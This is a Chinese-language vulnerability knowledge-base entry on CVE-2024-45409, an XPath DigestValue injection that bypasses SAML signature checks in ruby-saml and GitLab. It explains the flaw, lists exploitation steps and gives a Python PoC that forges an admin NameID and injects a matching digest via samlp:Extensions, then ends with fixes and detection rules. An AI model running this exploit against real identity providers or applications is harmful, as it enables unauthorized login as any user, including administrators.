---
id: web-generic-auth-saml-xpath-digestvalue-signature-bypass
title: SAML 响应注入伪造 DigestValue：XPath // 全局选取让摘要校验命中攻击者节点，签名不变即任意身份登录（CVE-2024-45409）
type: scenario
domain: web
path: web/generic/auth
technique: saml-xpath-digestvalue-injection-signature-bypass
tags:
- saml
- saml2
- xpath
- xml-signature
- digestvalue
- authentication-bypass
- account-takeover
- gitlab
- ruby-saml
- signature-wrapping
- samlp-extensions
cve:
- CVE-2024-45409
severity: critical
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1069
  verified_at: '2026-12-11T14:53:37+08:00'
  notes: 已对照原文通读及修复commit截图核对：//ds:DigestValue全局选取与./修复、samlp:Extensions注入伪造摘要流程一致；原文未明确受影响版本区间，未填versions正确；无来源/URL泄漏
url: /docs/web/generic/auth/web-generic-auth-saml-xpath-digestvalue-signature-bypass/
draft: false
kb_aliases:
- CVE-2024-45409
- GitLab SAML 认证绕过
- ruby-saml DigestValue 绕过
- SAML 签名绕过
- XPath 节点选择签名绕过
- XML 签名摘要混淆
---

## 一句话结论

SAML SP（如使用 ruby-saml 的 GitLab）用 `//ds:DigestValue` 在整个 Response 文档里取"第一个 DigestValue"来校验断言摘要，而 SignedInfo 签名校验只覆盖 SignedInfo 本身；攻击者把任意已签名响应中的 Assertion 内容改成目标身份（如管理员 NameID），重算摘要，再把该摘要作为伪造的 `ds:DigestValue` 塞进 Response 前部的 `samlp:Extensions`，两段校验就会分别通过：签名仍用原 SignedInfo 验真，摘要则命中攻击者节点，从而以任意身份登录。

## 原理

SAML Response 中 `ds:Signature` 的验证分两步：

1. **签名验证**：SP 用 IdP 证书公钥验证 `SignedInfo` 的签名（`SignatureValue`）。只要 `SignedInfo` 字节未变，该步必过。
2. **摘要验证**：SP 计算 Assertion（去掉 Signature 节点后）按 SignedInfo 中 `CanonicalizationMethod`/`DigestMethod` 规范化并哈希，再与 `DigestValue` 比较，确认断言未被篡改。

脆弱实现（ruby-saml，GitLab 的 SAML 登录即依赖它）在做第 2 步时，用 `REXML::XPath.first(ref, "//ds:DigestValue", {"ds" => DSIG})` 从整篇文档中取第一个 `ds:DigestValue`。`//` 是全局后代选择，不限定在 `ds:SignedInfo` 内部，因此取到的可以是攻击者注入的任意节点。

由此产生一个数据源错位：

- 签名校验读的是 `SignedInfo`（内含的原始 DigestValue 与原始断言自洽，签名有效）；
- 摘要校验读的却是"文档中第一个 DigestValue"——当攻击者在 Response 靠前位置（合法的 `samlp:Extensions`）插入伪造 DigestValue 后，它就是攻击者的值。

攻击者同时提供"被改过的断言"和"与之匹配的摘要"，摘要步通过；`SignedInfo` 一字未动，签名步也通过。SP 最终信任被篡改的 Assertion，按其中的 `NameID` 完成登录。本质是 XML 签名包装（Signature Wrapping）的一个变种：签名覆盖的元素与业务实际采信的元素不是同一份数据。

## 触发条件

- SP 启用 SAML 单点登录，且使用的 SAML 库在定位 DigestValue（及 DigestMethod/CanonicalizationMethod/Transforms 等相关节点）时使用 `//` 全局 XPath，而非限定在 Signature/Reference 子树内。
- 攻击者能持有一份 IdP 签发过的有效 SAML Response：通常只需在目标 SP 所属 IdP 上有任意有效账号（如可自助注册的用户），或截获任意一次合法登录的 SAMLResponse。
- 目标身份在 SP 侧已绑定 SAML（如管理员已开启 SAML 登录），攻击者据此构造对应 NameID。
- XML 解析器允许在 Response 中插入 `samlp:Extensions` 等 EXTENSIBLE 元素；SAML 2.0 schema 本身允许该元素，且实现通常不校验"文档中只能有一个 DigestValue"。
- 若库已将 XPath 改为 `./`（仅查 Signature/Reference 子树）、或强制校验重复/多余 DigestValue 与 schema，则利用失败。

## 利用步骤

1. 用自有账号走一次 SSO 登录，抓取 POST 到 SP ACS 的 `SAMLResponse`（Base64），解码得到完整 XML，记下 `ds:SignedInfo` 的 `CanonicalizationMethod`、`DigestMethod` 与 `ds:Reference URI`。
2. 修改 Assertion：把 `saml:NameID` 改成目标账号（如管理员邮箱/外部 UID），按需修改 AttributeStatement；保持 Assertion `ID` 与 `References` 不变，`ds:Signature` 原样保留。
3. 在本地删除 Assertion 内的 `ds:Signature` 节点，按第 1 步的算法做规范化与哈希，Base64 得到"新摘要"。
4. 在 Response 打开标签之后、所有其他元素之前插入伪造摘要（命名空间必须是 `http://www.w3.org/2000/09/xmldsig#`，保证 `//ds:DigestValue` 按文档序最先命中）：
   ```xml
   <samlp:Extensions>
     <DigestValue xmlns="http://www.w3.org/2000/09/xmldsig#">攻击者重算的摘要</DigestValue>
   </samlp:Extensions>
   ```
5. 重新序列化并 Base64 编码，作为 `SAMLResponse` POST 到 ACS（如 `/users/auth/saml/callback`）。
6. SP 验证 SignedInfo 签名通过；摘要校验取到第 4 步注入的值，与修改后断言匹配；会话以目标身份建立，实现任意用户（含管理员）登录。

## PoC

```python
# 示意：复算被篡改断言的 DigestValue 并插入 Response 前部（需与原始 SignedInfo 的算法一致）
import base64, hashlib
from lxml import etree

NS = {'samlp': 'urn:oasis:names:tc:SAML:2.0:protocol',
      'saml': 'urn:oasis:names:tc:SAML:2.0:assertion',
      'ds': 'http://www.w3.org/2000/09/xmldsig#'}

root = etree.fromstring(base64.b64decode(original_saml_response))
assertion = root.find('.//saml:Assertion', NS)

# 1. 篡改身份（示例：改成管理员邮箱）
assertion.find('.//saml:NameID', NS).text = 'admin@target.example'

# 2. 移除 Signature 后按 c14n 规范化并哈希（算法取自 SignedInfo，此处以 sha1 + 独占 c14n 示意）
sig = assertion.find('ds:Signature', NS)
sig.getparent().remove(sig)
canon = etree.tostring(assertion, method='c14n', exclusive=True)
digest = base64.b64encode(hashlib.sha1(canon).digest()).decode()

# 3. 把伪造 DigestValue 插入 Response 最前（samlp:Extensions 为合法位置）
ext = etree.Element('{urn:oasis:names:tc:SAML:2.0:protocol}Extensions')
dv = etree.SubElement(ext, '{http://www.w3.org/2000/09/xmldsig#}DigestValue')
dv.text = digest
root.insert(0, ext)

tampered = base64.b64encode(etree.tostring(root)).decode()
# 4. POST tampered 作为 SAMLResponse 到 ACS
```

```text
预期：签名校验使用未改动的 SignedInfo 通过；摘要校验取到 Extensions 中的伪造 DigestValue
与被篡改断言一致而通过；SP 以篡改后的 NameID 建立会话。
```

说明：原文未收录完整可执行 PoC，仅有公开检测模板与演示视频；上面是可复现的最小流程骨架，c14n 细节（inclusive namespaces、Signature 移除方式）必须与目标 SignedInfo 声明的算法严格一致。

## 变体与关联

- 同类根因：凡签名校验与业务取数不是同一份被签数据，均可套用"改业务数据 + 提供匹配摘要/引用"思路，如重复 `ID`/嵌套 Assertion 的 XML 签名包装、引用解析用全局 XPath 的实现。
- 变体：除 `samlp:Extensions` 外，任何位于真实 `ds:Signature` 之前、schema 允许的扩展元素都可承载伪造 `ds:DigestValue`；也可同时伪造 `DigestMethod` 等被 `//` 全局查找的节点。
- 关联：[[web-generic-xxe-saml-acs-parse-before-signature]]（SAML ACS 解析顺序问题）、[[web-java-component-manageengine-cve-2022-47966-saml-xmlsec-xslt-transform-rce]]（SAML 签名/转换处理缺陷）、[[cloud-cloud-iam-okta-malicious-saml-idp-assertion-any-user]]（伪造 IdP 断言）。
- 边界：需要一份合法签发的 SAML Response 作模板；目标身份须在 SP 侧存在并绑定 SAML；修复版库不再受影响。

## 检测与防御

- 修复（官方做法）：把定位 `DigestValue`/`DigestMethod`/`CanonicalizationMethod`/`Transforms` 的 XPath 从 `//ds:*` 改为 `./ds:*`，将查找限定在 Signature/Reference 子树内；升级 ruby-saml / omniauth-saml 及依赖它的 SP（GitLab 等）到已修复版本。
- 加固：先严格校验 SAML Response schema，再验签；只允许一个 `ds:Signature` 与一个 `ds:DigestValue`；通过 `ds:Reference URI` 的 ID 精确定位被签元素，拒绝重复 ID；摘要校验必须直接使用已验证 SignedInfo 内的 DigestValue，禁止另起一次全局查找。
- 检测：SAMLResponse 解码后出现 `ds:DigestValue` 位于 `ds:Signature` 之外、`samlp:Extensions` 内含签名命名空间元素、文档中存在多个 DigestValue、或 NameID 与 IdP 审计日志中实际签发的 subject 不一致；ACS 登录成功日志与 IdP 侧登录记录对不上即为强信号。
